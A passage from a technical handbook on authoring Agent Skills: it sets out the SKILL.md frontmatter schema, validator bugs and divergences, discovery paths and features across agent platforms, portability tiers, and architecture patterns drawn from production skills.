- **Open Governance (2026-11-04):** Donated to **Agent Skills, a Series of LF Projects, LLC** (AAIF / Linux Foundation; commits `83021e2` & `d6dd4b7`, PRs `#648`/`#649`).
- **Licensing:** **Apache-2.0** for code and specification; **CC-BY-4.0** for non-specification documentation.
- **TSC Posture:** 2 Lead Maintainers (`@maheshmurag`, `@dsp-ant`) + 5 Core Maintainers (`@rekram1-node`, `@nickcoai`, `@colindaymond`, `@digitarald`, `@kurtisvg`), individual membership. Explicitly adheres to a **small-specification philosophy with a high bar for additions**, explaining why client extensions live outside the core 6-field frontmatter allowlist.
- **Verified Adoption:** **46 official showcase clients** in `agentskills/agentskills` and **78 target agents** supported by `npx skills`.

#### Open Directory Layout (PR `#268`)
```text
skill-name/
├── SKILL.md          # Required: exact uppercase filename; YAML frontmatter + Markdown body
├── scripts/          # Optional: executable scripts (self-contained or documented deps)
├── references/       # Optional: on-demand docs (1 level deep from SKILL.md; TOC if >100 lines)
├── assets/           # Optional: static templates, schemas, icons, lookup tables
├── agents/           # Optional: subagent role prompts (skill-creator) or Codex openai.yaml
└── evals/            # Optional (authoring only; stripped on packaging): evals.json + fixtures
```

#### Exact 6-Field Core Frontmatter Schema (`ALLOWED_FIELDS`)

| Field | Required | Hard Spec Constraints | Portability & Validation Notes |
| :--- | :---: | :--- | :--- |
| `name` | **Yes** | 1–64 chars; lowercase alphanumeric + `-`; no leading/trailing `-`; no consecutive `--`; **must match parent directory name** (NFKC-normalized in `skills-ref`). | Use **ASCII kebab-case verb-noun** (`^[a-z0-9]+(-[a-z0-9]+)*$`)—Anthropic's `quick_validate.py` and VS Code reject non-ASCII/special chars, and Claude Skills API rejects reserved words (`anthropic`, `claude`). |
| `description` | **Yes** | 1–1,024 chars; non-empty; states *what* it does and *when* to use it. | Avoid `<` and `>` (rejected by `quick_validate.py` and Skills API); avoid literal `---` inside value (breaks `skills-ref` parser); quote or use `>-` to avoid unquoted-colon YAML failures. |
| `license` | No | Short SPDX ID or pointer to bundled file (e.g., `Complete terms in LICENSE.txt`). | Not type/length checked by `skills-ref`. |
| `compatibility` | No | 1–500 chars if provided; environment, CLI, runtime, or network prerequisites. | Omit unless real external prerequisites exist. |
| `metadata` | No | Flat `dict[str, str]` map (e.g., `author`, `version`). | Official extension point. Never store nested maps/booleans here if strict spec compliance is required (`skills-ref` coerces values via `str(v)`; tracked in issue `#514`). |
| `allowed-tools` | No | Space-separated string *(Experimental)*, e.g., `Bash(git:*) Bash(jq:*) Read`. | **Known ecosystem fracture (`#144`):** Audit of 256 community skills found 36 (14%) use 3 conflicting formats (inline YAML array `[Read, Write]` is most common, block list `- Read`, or space string). `strictyaml` rejects `[Read, Write]`! |

#### Path & Linking Hygiene
- Always use **POSIX forward slashes (`/`)** in every link and command (`scripts/validate.py`, `references/schema.md`)—Windows backslashes fail on Linux/macOS containers.
- Keep all file references **strictly one level deep from `SKILL.md`** and relative to the **skill root** (even when referenced inside `references/*.md`).

#### Key Active Spec Proposals Affecting Architects
- **Standard Dir (`#15`, `#589`):** Converged de facto on `.agents/skills/` (documented in `adding-skills-support.mdx`, not mandated in `specification.mdx`); `#589` explores OS-level dirs.
- **Invocation Controls (`#105`):** Proposes adopting `disable-model-invocation`, `model`, `context`, `agent`—already mentioned in client guide examples but **still rejected by `skills-ref validate`**.
- **`.well-known` HTTP Discovery (`PR #254`, `#255`):** RFC 8615 `/.well-known/agent-skills/index.json` (`$schema: 0.2.0`) supporting `skill-md` or `archive` + `digest: "sha256:..."` + path-traversal/zip-bomb checks.
- **Composition & Mid-Session Skew (`#100`, `#110`, `#46`):** No cross-skill dependency/import primitive exists yet (hence Anthropic vendors shared helpers per skill); `#46` flags **mid-session version skew** when a global skill updates on disk after `SKILL.md` v1 is already loaded.

### 2.2 `skills-ref` Reference Internals & Validator Divergence

Audited directly from `agentskills/agentskills/skills-ref/src/skills_ref/` (`v0.1.0`, Python `>=3.11`, `click>=8.0`, `strictyaml>=1.7.3`):

```bash
skills-ref validate ./path/to/my-skill
skills-ref read-properties ./path/to/my-skill
skills-ref to-prompt ./path/to/skill-a ./path/to/skill-b
```

```python
from pathlib import Path
from skills_ref import validate, read_properties, to_prompt

errors = validate(Path("my-skill"))          # [] when strictly valid
props = read_properties(Path("my-skill"))    # Lenient: skips validate()
xml = to_prompt([Path("skill-a"), Path("skill-b")])
```

**Six Verified Source-Code Edge Cases in `skills-ref`:**
1. **No UTF-8 BOM or leading whitespace (`parser.py`):** `content.startswith("---")` raises `ParseError` on `\ufeff---` or a leading blank line.
2. **Naive `split("---", 2)` (`parser.py`):** Splits on the **next literal `---` substring anywhere in frontmatter** (even inside a description string like `Converts A --- B`), silently corrupting or failing parsing.
3. **Missing `encoding="utf-8"` (`parser.py` & `validator.py`):** `skill_md.read_text()` uses the OS default locale—on Windows (`cp1252`), UTF-8 em-dashes (`—`) or i18n names can raise `UnicodeDecodeError`.
4. **`strictyaml` rejects flow syntax (`parser.py`):** Rejects `[Read, Write]`, `{a: b}`, anchors, and explicit tags (causing the #1 community `allowed-tools` format to fail), and silently flattens nested `metadata` dicts via `str(v)`. Note also `read_properties` sets `props.metadata = None` when omitted (overriding the dataclass default factory).
5. **Unvalidated optional fields & whitespace asymmetry (`validator.py`):** `_validate_name` calls `.strip()` before measuring length/match while `_validate_description` does not; `compatibility: ""` passes because empty string is unchecked; `license`, `allowed-tools`, and `metadata` types are unvalidated; `find_skill_md` silently falls back to lowercase `skill.md`.
6. **XML Escaping Bug in `prompt.py`:** `to_prompt()` escapes `name` and `description` with `html.escape()`, **but writes `<location>` raw without `html.escape()`**—any path containing `&`, `<`, or `>` (e.g., `/repos/r&d/skill/SKILL.md`) emits malformed XML!

#### Critical Tooling Divergence: `skills-ref/validator.py` vs. Anthropic `quick_validate.py`

| Dimension | `agentskills/skills-ref` (`validator.py`) | `anthropics/skills` (`quick_validate.py`) | Portable Authoring Rule |
| :--- | :--- | :--- | :--- |
| **YAML Parser** | `strictyaml.load` (rejects `[a, b]` flow style; keeps `1.0` as string) | `yaml.safe_load` (PyYAML; accepts flow style; converts `1.0` to float) | Quote numeric strings (`"1.0"`); use space-delimited `allowed-tools` or omit for Tier A. |
| **Frontmatter Delimiters** | `content.split("---", 2)` (breaks on inline `---`) | `re.match(r'^---\n(.*?)\n---', ..., re.DOTALL)` (**breaks on Windows `\r\n` CRLF!**) | Always save `SKILL.md` with **LF line endings, UTF-8 no BOM**, and no inline `---` in YAML. |
| **Name Charset** | Unicode `isalnum()` + NFKC normalization | Strict ASCII `^[a-z0-9-]+$` | Use **ASCII lowercase kebab-case** only. |
| **Folder-Name Match** | Enforced (NFKC `dir_name == name`) | **Not checked** | Always match folder name and `name:` identically. |
| **Empty `name`/`description`** | Rejected | **Bug:** `if name:` / `if description:` guards silently pass `""` | Run **both** validators or CI schema checks. |
| **`<` / `>` in `description`** | Allowed (escaped later) | **Rejected outright** (`cannot contain angle brackets`) | Never put `<` or `>` inside `description`. |
| **Filename Case** | `SKILL.md`, fallback `skill.md` | Strictly `SKILL.md` | Always name the file exact uppercase **`SKILL.md`**. |

### 2.3 Master Cross-Platform Feature & Extension Matrix (8 Platforms + Skills API)

| Dimension | `agentskills.io` Core | Claude Code | Claude Skills API (GA) | OpenAI Codex (`>=0.176.0`) | VS Code / GitHub Copilot | Google Gemini CLI | Google Antigravity | Cursor (Grok Build) | OpenCode |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| **Project Discovery Path** | `.agents/skills/` *(conv.)* | `.claude/skills/` *(symlink `.agents/skills/`)* | N/A (Upload via `/v1/skills`) | `.agents/skills/` (walks `$CWD` → `$REPO_ROOT`) | `.github/skills/`, `.claude/skills/`, `.agents/skills/` | `.agents/skills/` > `.gemini/skills/` | `.agents/skills/` (walks up to `.git`/`.jj`) + `skills.json` | `.agents/skills/`, `.cursor/skills/`, `.claude/skills/`, `.codex/skills/` *(TUI: `.grok/skills/`)* | `.opencode/skills/` > `.agents/skills/` > `.claude/skills/` (≤6 levels) |
| **User / Global Path** | `~/.agents/skills/` | `~/.claude/skills/` | Workspace `/v1/skills` | `~/.agents/skills/`, `/etc/codex/skills/` | `~/.copilot/skills/`, `~/.agents/skills/`, `~/.claude/skills/` | `~/.agents/skills/` > `~/.gemini/skills/` | `~/.gemini/config/skills/` > `~/.agents/skills/` *(CLI: `~/.gemini/antigravity-cli/skills/`)* | `~/.agents/skills/` (both UIs), `~/.cursor/skills/` (Cloud sync) | `~/.config/opencode/skills/` > `~/.agents/skills/` > `~/.claude/skills/` |
| **Frontmatter Accepted** | **6 core fields** | **20 fields** (6 core + 14 CC extensions) | **6 core fields ONLY** *(hard error on extras!)* | Core + `agents/openai.yaml` sidecar | Core + `argument-hint`, `user-invocable`, `disable-model-invocation`, `context` (exp.) | `name` + `description` required (malformed = silent ignore) | `name` (opt), `description` (req), `disable-slash-command` | `name`, `description`, `paths` (`globs`), `disable-model-invocation`, `icon`, `color`, `metadata` | `name`, `description`, `disable-model-invocation`, `metadata.opencode/autoinvoke` |
| **Explicit User Trigger** | `/skill` or `$skill` | `/skill-name` (stack ≤6 inline in terminal) | `container.skills` API param | `$skill-name`, `/skills`, `@skill` (ChatGPT) | `/skill-name` | `/skills` mgmt + auto | `/skill-name` | `/skill-name` (+ `Alt+Enter` Custom Mode) | `@skill-id` *(path-derived case-sensitive ID)* |
| **Model Activation** | File-read or tool | `Skill` tool | Container `/skills/{name}/` + bash | File-read (**names+paths only by default in `>=0.176.0`**) | Skill tool / progressive load | `activate_skill` + **hard UI consent gate** | Direct file-read (`SKILL.md`) | Agent decides + auto-inject | `skill` tool (body + ≤10 resource paths) |
| **Disable Auto-Invoke** | *(ext.)* | `disable-model-invocation: true` | Omit from `container.skills` | `agents/openai.yaml` `allow_implicit_invocation: false` | `disable-model-invocation: true` | `/skills disable` | *(explicit naming / manifest exclude)* | `disable-model-invocation: true` | `disable-model-invocation: true` or `metadata.opencode/autoinvoke: false` |
| **Hide from `/` Menu** | *(ext.)* | `user-invocable: false` | N/A | N/A | `user-invocable: false` | N/A | `disable-slash-command: true` | N/A | N/A |
| **Precedence on Collision** | Project > User | **Enterprise > Personal > Project** > `.claude/commands/` *(plugins namespaced)* | Explicit `skill_id` + `version` | **Does NOT merge** (both appear in picker!) | Both appear; primary root wins in Codex bridge | Workspace > User > Ext > Built-in (`.agents` > `.gemini`) | CLI override > Repo personal > Workspace > `~/.gemini/config` > `~/.agents` > Built-in | Native > compat | **Last registered wins** (`opencode.json` > `.opencode` > `~/.config/opencode` > `.agents` > `.claude` > built-in) |

#### Platform-Specific Deep Mechanics Every Architect Must Know

- **Claude Code (20 Frontmatter Fields & Preprocessing):**
  - **14 Extensions beyond core 6:** `when_to_use`, `argument-hint`, `arguments` (named positional `$issue`, missing → `""` vs missing `$N` → literal), `disable-model-invocation`, `user-invocable`, `disallowed-tools`, `model`, `effort` (`low|medium|high|xhigh|max`), `context: fork`, `agent` (`Explore|Plan|general-purpose|<custom>`), `background` (default `true`!), `hooks` (`PreToolUse`/`PostToolUse`/`Stop`; capped at **1,024 hooks & 16,384 matcher chars** per source/session—overflow registers **zero** hooks), `paths` (glob activation), `shell` (`bash|powershell`).
  - **Substitutions:** `$ARGUMENTS`, `$ARGUMENTS[N]` / `$N`, `$name`, `${CLAUDE_SESSION_ID}`, `${CLAUDE_EFFORT}`, `${CLAUDE_SKILL_DIR}`, `${CLAUDE_PROJECT_DIR}`, `${CLAUDE_PLUGIN_ROOT}`, `${CLAUDE_PLUGIN_DATA}`. Dual-expanded in body AND `allowed-tools` Bash rules for zero-prompt bundled scripts. Escape literal `$` with single `\$1` (`\\$1` still expands `$1`).
  - **Dynamic Context Injection (`` !`cmd` `` and ` ```! `):** Runs *before* Claude sees `SKILL.md` (single-pass, 2-min timeout, recognized only at line start or after whitespace, never prompts interactively; non-zero exit aborts entire skill except exit `1` on `grep`/`git diff`). **Critical Security Caveat:** Bypasses `PreToolUse` completely—must guard with **`PreSkillShellCommand`** (in settings/plugin, not the skill's own frontmatter!) or enterprise kill switch `"disableSkillShellExecution": true`.
  - **Discovery Nuances:** Official Claude Code docs do **not** natively scan `.agents/skills/`; symlink `.agents/skills/<name>` into `.claude/skills/` (Claude Code follows and deduplicates symlinks). Nested monorepo `<subdir>/.claude/skills/` lazy-load on file access—**disabled while sandbox is enabled**. MCP Server Skills (v2.1.331+) strip 11 sensitive frontmatter fields, `` !`cmd` ``, and `${CLAUDE_PROJECT_DIR}`/`${CLAUDE_SESSION_ID}`. Controls: `skillOverrides` (`"on"`, `"name-only"`, `"user-invocable-only"`, `"off"`), `/skill-doctor`, `/context`, `/doctor`, `/reload-skills`.
- **Claude Platform Skills API (GA), Managed Agents & Agent SDK:**
  - **GA Stable (`/v1/skills`, no beta header):** Requires `code_execution_20250825` tool and `container.skills` (`type: "anthropic"` pre-built `pptx`/`xlsx`/`docx`/`pdf` or `type: "custom"` `skill_01...`). Always pin `version` (`"skver_01..."` or date `"20251013"`), never `"latest"` in prod. Mounted at `/skills/{SKILL.md-name}/` (not `skill_01...`).
  - **Breaking GA Changes & Compliance:** `DELETE /v1/skills/{id}` **cascades and deletes ALL versions immediately**; deleting a skill's *only* version returns 400. **NOT eligible for ZDR or HIPAA.** No auto-sync across API, claude.ai, and Claude Code.
  - **Managed Agents (`managed-agents-2026-04-01` Beta):** Attach skills via agent `skills` array or mounted GitHub repo; configurable network per environment.
  - **Claude Agent SDK:** Filesystem-only (`settingSources` must explicitly include `"project"`/`"user"` if set); `skills: [...]` takes exact names only (no wildcards); inspect loaded user-invocable skills via `system` `init` message.
- **OpenAI Codex (`v0.176.0+`):** `omit_skill_descriptions = true` by default—`name` alone must carry implicit trigger clarity (`audit-sql-migrations`, not `sql`). Isolates Codex UI, `policy.allow_implicit_invocation`, and MCP `dependencies.tools` inside `agents/openai.yaml`. Granular disable via `[[skills.config]]` (`path` or `name`, last match wins) and `[skills.bundled] enabled = false`.
- **VS Code & GitHub Copilot:** Local harness deprecated Feb 2027; `.github/prompts/*.prompt.md` deprecated in favor of Agent Skills. Supports `package.json` `contributes.chatSkills`, experimental `context: fork` (`github.copilot.chat.skillTool.enabled`), experimental MCP skills (`chat.agentHost.mcpSkills.enabled` with independent trust dialog), and first-class **`gh skill`** CLI (`v2.90.0+`). Never put `/`, `:`, or `.` inside `name` (silent load failure).
- **Google Gemini CLI:** Mandatory interactive **UI security consent gate** on `activate_skill` before injecting body and adding folder to allowed read paths.
- **Google Antigravity:** Supports `.agents/skills.json` manifests (`entries`, `inherits`, `exclude`), versioned directories (`skills/<package>/<version>/SKILL.md` resolving `stable` or highest SemVer), `.git` & Jujutsu `.jj` ancestor discovery, and `.gemini/config.json` `personal_customization_dir`. **Security note:** Restricted Mode blocks executable hooks/MCP but **still loads workspace Markdown skills** without folder trust.
- **Cursor (rebranded Grok Build, Nov 30, 2026):** Retains `.cursor/skills/` alongside `.agents/skills/` and Terminal UI `.grok/skills/` (`~/.agents/skills/` is the sole shared user dir). Supports recursive category folders, automatic monorepo package scoping, and `/migrate-to-skills`.
- **OpenCode:** Supports flat `.md` or nested `SKILL.md`, HTTP `index.json` catalogs, path-derived case-sensitive IDs, native MCP skills (`io.modelcontextprotocol/skills`) with **SHA-256 verification** (`*@sha256:*` `ask` rule defeats rug-pulls), and **non-overridable managed deny policies** (`skill.use` → `*:*`).

### 2.4 Three-Tier Portability Architecture & Graceful Degradation Rules

1. **Tier A — 100% Universally Portable Core (Runs Everywhere Including Skills API & `claude.ai`):**
   - Path: `.agents/skills/<verb-noun-name>/SKILL.md` (strictly 1 level deep; symlink into `.claude/skills/` for Claude Code).
   - Frontmatter: **ONLY** the 6 core fields (`name`, `description`, optional `license`, `compatibility`, flat-string `metadata`, optional space-delimited `allowed-tools`).
   - Naming: ASCII `^[a-z0-9]+(-[a-z0-9]+)*$`, `<= 64` chars, matching folder name, descriptive verb-noun.
   - Body: **`<= 450 lines` and `<= 20,000 bytes`**, LF line endings, UTF-8 no BOM, POSIX `/` relative links 1 level deep, zero `<` / `>` in `description`, zero inline `---` in YAML.
2. **Tier B — Gracefully Degradable Extensions (Ignored Safely on Unsupported Local Clients; **Blocked on Skills API / `claude.ai` / `skills-ref`**):**
   - `disable-model-invocation: true` (Claude Code, VS Code, Cursor, OpenCode) + paired `agents/openai.yaml` (`allow_implicit_invocation: false`) for Codex.
   - `user-invocable: false` (Claude Code, VS Code) + paired `disable-slash-command: true` for Antigravity.
   - `paths` (Claude Code, Cursor), `context: fork` (Claude Code, VS Code experimental).
   - *API/Upload Rule:* If publishing to `claude.ai` or Claude Skills API, **strip all Tier-B keys** at build/packaging time—otherwise uploads fail with hard `Unexpected key(s) in SKILL.md frontmatter`.
3. **Tier C — Client-Only Traps (Never Gate Core Correctness on These):**
   - Claude Code `` !`cmd` `` and ` ```! ` dynamic injection (renders as raw literal text on Codex, Copilot, Gemini CLI, Antigravity, Cursor, OpenCode!), `$ARGUMENTS` / `${CLAUDE_*}`, `hooks`, `model`, `effort`, `shell`.
   - VS Code `#file:` links (use standard Markdown `[file](references/file.md)` instead—works everywhere including VS Code).
   - OpenCode flat `<name>.md` files, Antigravity `<package>/<version>/SKILL.md` nesting, Cursor `icon`/`color`.

**Graceful Degradation Recipe for Cross-Client Complex Skills:**
- Replace `` !`git diff` `` with an explicit procedural step (*"Run `git diff --staged` via your shell tool"*).
- Replace `${CLAUDE_SKILL_DIR}` with relative paths (`scripts/validate.py`) plus *"Resolve all relative paths against this skill's directory."*
- Replace `$ARGUMENTS` with natural fallback (*"Use the target path or PR number supplied by the user; if none was provided, ask before proceeding"*).
- Front-load critical invariants in the first 150 lines / 15 KB so both Claude Code's 5K compaction cap and Antigravity's 24 KB preload truncation preserve core rules.

---

## 3. Architecting Complex & Lengthy Skills (7 Battle-Tested Production Patterns)

### 3.1 Quantitative Benchmarks from Flagship Production Skills

Direct structural measurements from `anthropics/skills` (`main` branch) plus `zyne.store`'s `context-window-architect` prove how real complex skills scale to **3,500+ lines of domain knowledge** without ever violating progressive-disclosure budgets:

| Production Skill | `SKILL.md` Size | Supporting Markdown | Scripts & Helpers | Additional Assets | Proven Architectural Archetype |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **`context-window-architect`** | **78 lines** (~1.8K tok) | External 781L master handbook | None | None | **Thin Router + Exact Line-Range Jump Map** |
| **`docx`** | **93 lines** / 7.4 KB | None | 3 domain scripts + vendored `scripts/office/` | 5 XML templates + **39 `.xsd` schemas** | **Gotcha-First Compressed Router + XSD/Redline Validator** |
| **`webapp-testing`** | **96 lines** / 3.9 KB | None | `scripts/with_server.py` (3.7 KB) | `examples/` (3 Playwright snippets) | **ASCII Decision Tree + Black-Box Script Wrapper** |
| **`xlsx`** | **105 lines** / 9.7 KB | None | `scripts/recalc.py` (34.3 KB) + vendored `scripts/office/` | **39 `.xsd` schemas** | **Gotcha-First Router + Mandatory Formula Recalc Gate** |
| **`mcp-builder`** | **253 lines** / 11.1 KB | **5 guides in `reference/` totaling 3,291 lines / 118 KB** | `connections.py`, `evaluation.py`, `example_evaluation.xml` | Live `sitemap.xml` / `llms.txt` fetches | **4-Phase Multi-SDK Router + Live Doc Hydration** |
| **`pptx`** | **272 lines** / 28.2 KB | None | 5 domain scripts + vendored `scripts/office/` | **39 `.xsd` schemas** | **Gotcha-First Playbook + 3-Tier Content/XSD/Visual QA** |
| **`pdf`** | **315 lines** / 8.0 KB | `FORMS.md` (295L), `REFERENCE.md` (613L) at skill root | **8 micro-scripts** (268 B to 4.3 KB) | None | **Quick-Ref + Dual-Track Plan-Validate-Execute Pipeline** |
| **`skill-creator`** | **486 lines** / 33.0 KB | `references/schemas.md` (431L); `agents/{grader,comparator,analyzer}.md` (702L) | 8 Python scripts + `eval-viewer/generate_review.py` | 2 HTML review apps (52 KB) | **Multi-Env Orchestrator + Subagent Triad + Eval Loop** |

> **Key Architectural Takeaway:** Zero of Anthropic's 7 flagship production skills exceed 500 lines (`skill-creator` peaks at **486 lines**). Whenever total domain knowledge crosses ~600–3,500+ lines, `SKILL.md` stays a **lean 78–315 line router** delegating depth to targeted file reads or black-box scripts.

### 3.2 Seven Production Architecture Patterns

1. **Pattern 1 — Thin Router + Exact Line-Range Jump Map (`context-window-architect`):**
   - Keep `SKILL.md` `<= 150 lines` containing only: (a) self-governance SLA, (b) consultation/execution intake steps, (c) a compact `Topic | Section | Exact Lines` table pointing into the authoritative handbook or `references/` file, and (d) top gotchas.
   - Eliminates Chroma Context Rot by ensuring only 40–90 relevant lines enter context instead of a 700+ line monolith.
2. **Pattern 2 — Gotcha-First Compressed Routers (`docx`, `xlsx`, `pptx`):**
   - Open with a 3–4 row `Task → Approach` routing table, explicitly list preinstalled libraries (eliminating wasted `npm`/`pip` install turns), and devote ~70% of `SKILL.md` exclusively to silent footguns the model gets wrong (e.g., `docx-js` defaults to A4; `ShadingType.SOLID` renders black; `pptxgenjs` mutates option objects in place and unescaped `&` corrupts OOXML; `openpyxl` omits cached formula values).
3. **Pattern 3 — One-Level-Deep Modular `references/` with Conditional Load Triggers (`pdf`, `mcp-builder`):**
   - Partition large knowledge into single-topic files directly linked from `SKILL.md` (never `SKILL.md → a.md → b.md`, which triggers `head -100` partial reads and silent omissions).
   - Add a **Table of Contents** at the top of every reference file **> 100 lines**, and include `grep` quick-search hints for large schema catalogs so irrelevant sections never load.
4. **Pattern 4 — Deterministic Plan-Validate-Execute Dual-Track Pipelines (`pdf/FORMS.md`):**
   - Run a tiny probe script (`check_fillable_fields.py`, 268 bytes) to deterministically branch into Track 1 (AcroForm JSON plan `field_values.json` → schema validator → filler) vs. Track 2 (coordinate math / visual bounding-box check → validation image → annotation filler).
   - Intermediate JSON plans decouple LLM reasoning from file mutation so deterministic scripts catch invalid IDs, overlapping boxes, or bad coordinates *before* touching the target file.
5. **Pattern 5 — Multi-Tier Content + Diff-Baselined Schema + Fresh-Subagent Visual QA (`pptx`, `docx`, `xlsx`):**
   - Wire three deterministic closing gates:
     1. **Content QA:** Extract text (`slide_text.py`) and grep for leaked placeholders (`\bx{3,}\b|lorem|ipsum|\bTODO|\[insert`).
     2. **Diff-Baselined Schema & Formula QA:** Run `validate.py out.pptx --original src.pptx` so pre-existing template schema errors do not mask agent regressions; run `validate.py out.docx --original doc.docx --auto-repair --author "<name>"` to enforce tracked-change `<w:ins>`/`<w:del>` hygiene; run `recalc.py output.xlsx` and **parse the JSON `status`/`total_errors` fields** (never trust exit code `0` alone—`recalc.py` exits `0` even when `status == "errors_found"`!).
     3. **Fresh-Subagent Visual QA:** Convert via sandbox-safe LibreOffice wrapper (`scripts/office/soffice.py`, since bare `soffice` hangs in sandboxes) → `rm -f slide-*.jpg` (preventing stale-image clobbering) → `pdftoppm -jpeg` → inspect in a **fresh subagent** to defeat generator confirmation bias.
6. **Pattern 6 — Phase-Gated Multi-SDK Routing + Live `llms.txt` / `sitemap.xml` Hydration (`mcp-builder`):**
   - Organize multi-stage builds into explicit sequential phases (`Research & Planning → Implementation → Review & Test → Evaluations`) with explicit *"Load `./reference/<sdk>.md`"* gates only at the matching branch, plus hard version-branch guardrails (*"Pick SDK v2 OR legacy v1 upfront—never mix"*).
   - Keep durable architectural heuristics local while fetching fast-changing upstream protocol docs live via `llms.txt` or `sitemap.xml` (`.md` suffix)—**restricted strictly to trusted, first-party allowlisted domains** (never arbitrary URLs; see Section 9 `T2`).
7. **Pattern 7 — Vendored Shared Helpers, Forked Subagent Isolation & Multi-Environment Orchestrators (`scripts/office/`, `context: fork`, `skill-creator`):**
   - **Vendor, don't cross-import:** Because `agentskills.io` has no cross-skill dependency resolver (`#100`, `#110`), `docx`, `pptx`, and `xlsx` each vendor an identical copy of `scripts/office/` (including all 39 `.xsd` schemas) synced from a shared build source in the authoring repo.
   - **Forked Subagent Topology (`context: fork` + Anthropic vs. Cognition Law):**
     - Use `context: fork` (or delegated subagents) **only** for self-contained tasks with an explicit action (parallel read-only research/audit, noisy test/log absorption, visual QA, CaMeL untrusted-data quarantine) returning `<= 1,500`-token summaries + **Filesystem Artifact Bypass** (write large outputs directly to disk rather than playing "telephone game" through parent chat).
     - Keep tightly coupled state-mutating edits in a **single linear writer** (or frozen-interface Git worktrees with disjoint file ownership).
     - **Claude Code `context: fork` Gotchas:** Forked skills receive **zero conversation history** (useless for guideline-only skills), default to **`background: true`** (narrower toolset + file edits applied **outside `/rewind` checkpoints**—explicitly set `background: false` when foreground blocking and full tools are required), and `Explore`/`Plan` agents **omit `CLAUDE.md` and git status**.
     - Embed **`<subagent_policy>` damping** in orchestrator skills so eager frontier models (`Opus 4.6/5`) do not spawn subagents for single-file edits or trivial `grep` calls.
   - **Multi-Environment Graceful Orchestration (`skill-creator`):** Include explicit degradation paths inside orchestrator skills for full CLI harnesses (Claude Code: subagents + `claude -p` + local server UI), headless desktop/cloud sandboxes (Cowork: `--static` standalone HTML + downloaded `feedback.json`), and chat-only sandboxes (Claude.ai: inline qualitative review, skip subprocess evals, preserve packaging).

---

## 4. Authoring Craft, Frontier Calibration & Instruction Patterns

### 4.1 Grounding in Real Sessions & Project Artifacts

Never ask an LLM to draft a complex skill cold from training data—that yields hollow filler (*"follow best practices"*, *"handle errors appropriately"*).

1. **Claude A / Claude B Iterative Loop:**
   - **Claude A (Author/Refiner):** Solve a real, messy task interactively once; extract the exact working sequence, every correction you gave, real I/O schemas, and counterintuitive project gotchas into a lean draft.
   - **Claude B (Fresh Tester):** Run real tasks in a **brand-new session** (zero authoring context bleed) with only the skill available.
2. **Mine Real Project Artifacts:** Feed actual runbooks, postmortems, PR review comments, API schemas, and bug-fix commits into the drafting prompt.
3. **Inspect Execution Traces & Navigation Telemetry:** Read the *trace*, not just the final answer. Watch for unexpected file-read orders, missed reference links, over-read files (promote key rules into `SKILL.md`), or never-read files (prune or sharpen conditional triggers).

### 4.2 Calibrating Degrees of Freedom, Defaults & Procedures

Match instruction rigidity to task fragility using Anthropic's **Narrow Bridge vs. Open Field** model:

| Task Fragility | Freedom Level | Instruction Technique |
| :--- | :--- | :--- |
| **Low fragility** (code review, research synthesis, architecture advice) | **High freedom** (*open field*) | Prose heuristics, evaluation criteria, and **why** the goal matters; let the model adapt to context. |
| **Medium fragility** (structured reports, API integrations, boilerplate) | **Medium freedom** | Parameterized templates or pseudocode with explicit tunable knobs. |
| **High fragility** (DB migrations, OOXML/PDF edits, release deploys, compliance formats) | **Low freedom** (*narrow bridge with cliffs*) | Exact CLI commands, pinned flags, ordered checklists, and deterministic validation scripts—zero improvisation. |

**Four Core Authoring Laws:**
- **Concise Is Key ("The context window is a public good"):** Assume the model is already smart. Challenge every paragraph: *"Would the model get this wrong without these lines?"* If not, delete it.
- **Colleague Test & Motivation Over Bare Prohibitions:** Explain **why** a constraint exists (reasoning-based rules generalize to unseen edge cases; frequent ALL-CAPS `ALWAYS`/`NEVER`/`MUST` is an explicit yellow flag in `skill-creator`). Replace vague adjectives (*"brief"*) with numeric bounds (*"<= 5 bullets"*), and explicitly authorize `"I don't know"` / `BLOCKED` / `null` when evidence or prerequisites are missing.
- **Defaults, Not Menus:** Prescribe **one primary tool/library** plus at most **one explicit escape hatch** (*"Use `pdfplumber` for text extraction; fall back to `pdf2image` + `pytesseract` only for scanned OCR PDFs"*).
- **Procedures Over Declarations:** Teach *how to solve the class of problem* (*"Inspect `references/schema.yaml`, join on `_id`, apply filters"*) rather than hardcoding one instance's answer.

### 4.3 Frontier Model Calibration & Unhobbling (2026 Standards)

Aligned with [Prompt Engineering Master Playbook](../prompt-engineering/prompt-engineering-guide.md) (Sections 3–4), every skill authored or updated for 2026 frontier models (`Claude 4.6/5.x`, `Gemini 3/4`, `GPT-5/Codex`) must obey six calibration rules:

1. **Retire Obsolete Reasoning Scaffolds:** **Never** instruct models inside a skill to emit `<thinking>` or `<brainstorm>` tags or call a custom `think` tool (**`Claude Opus 5.5` may decline requests** asking it to output reasoning text). Rely on native adaptive thinking.
2. **Zero Trailing Assistant Prefills:** Skills, eval harnesses, and client wrappers targeting Claude 4.6+/5.x APIs must use Structured Outputs, tool enums, or `user`-turn continuations—never trailing assistant prefills (**HTTP 400**).
3. **Eliminate Per-Tool-Call Reviewer Loops:** Never architect a skill with a reviewer agent firing after every tool call (**+89% cost, 0% accuracy gain**). Use native adaptive thinking plus **one final completion gate** against objective acceptance criteria.
4. **Strip Emotional Pressure & Shout-Caps:** Remove threats, urgency theater, and `CRITICAL/MUST/ALWAYS` caps—zero accuracy benefit and active overtriggering on frontier models.
5. **Declare Action Posture & Parallel Tooling Explicitly:**
   - Mutation/build skills: explicit **default-to-action** posture paired with **Reversibility / Blast-Radius gates** (require confirmation only for destructive or externally visible actions).
   - Audit/consultation/review skills: explicit **read-only / investigate-before-answering** posture (never speculate on unread files).
   - Authorize parallel read-only tool batching while forbidding parameter guessing; embed **Scratch Cleanup** (delete temp files before finishing) and **Anti-Test-Gaming** (never weaken assertions or hardcode fixture outputs to pass tests).
6. **Test Across All Target Model Tiers (Haiku / Sonnet / Opus):**
   - **Small/Fast (Haiku):** Does the skill give enough concrete guidance without ambiguity?
   - **Balanced (Sonnet):** Is routing clear, crisp, and token-efficient?
   - **Frontier (Opus):** Does it avoid over-explaining, micromanaging, or overtriggering?

### 4.4 Core Instruction Patterns, MCP Naming & Official Anti-Patterns

**Five Highest-ROI Instruction Patterns:**
1. **Gotchas Section (Highest ROI):** Front-load counterintuitive environment facts directly in `SKILL.md` (soft-delete `WHERE deleted_at IS NULL`, `/health` vs `/ready`, sandbox quirks). Every real-world agent mistake becomes a 1-line gotcha.
2. **Concrete Output Templates:** Inline compact templates in `SKILL.md`; place lengthy or conditional templates in `assets/`.
